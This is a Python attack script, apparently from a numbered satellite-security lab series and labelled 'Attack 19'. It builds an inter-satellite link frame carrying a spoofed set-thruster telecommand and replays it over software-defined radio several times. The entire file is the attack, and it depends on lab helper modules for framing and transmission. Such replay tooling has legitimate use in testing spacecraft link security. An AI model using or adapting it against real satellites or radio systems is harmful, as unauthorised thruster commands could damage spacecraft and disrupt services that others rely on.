#!/usr/bin/env python3
"""Attack 19 over the air: replay the same ISL frame by SDR.

Builds the identical frame as 19_isl_replay_usb.py and retransmits it
--count times. Radio transmit is lab-specific -- see _isl_rf.transmit().
"""
from __future__ import annotations

import argparse
import os
import sys

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
from _isl_lib import (build_isl_frame, build_spp_tc,  # noqa: E402
                      ISL_NODE_SAT_A, APID_TC_SET_THRUSTER)
import _isl_rf  # noqa: E402


def main() -> int:
    ap = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    ap.add_argument("--dst", default="0x0B")
    ap.add_argument("--count", type=int, default=2)
    args = ap.parse_args()

    spp = build_spp_tc(APID_TC_SET_THRUSTER, bytes([0x00, 0xFA, 0x19]))
    frame = build_isl_frame(src=ISL_NODE_SAT_A, dst=int(args.dst, 0), ttl=4,
                            counter=0x19, flags=0, hops=[ISL_NODE_SAT_A], spp=spp)
    _isl_rf.transmit(frame, repeats=args.count)
    print(f"[+] replayed frame {args.count}x ({len(frame)} B each)")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
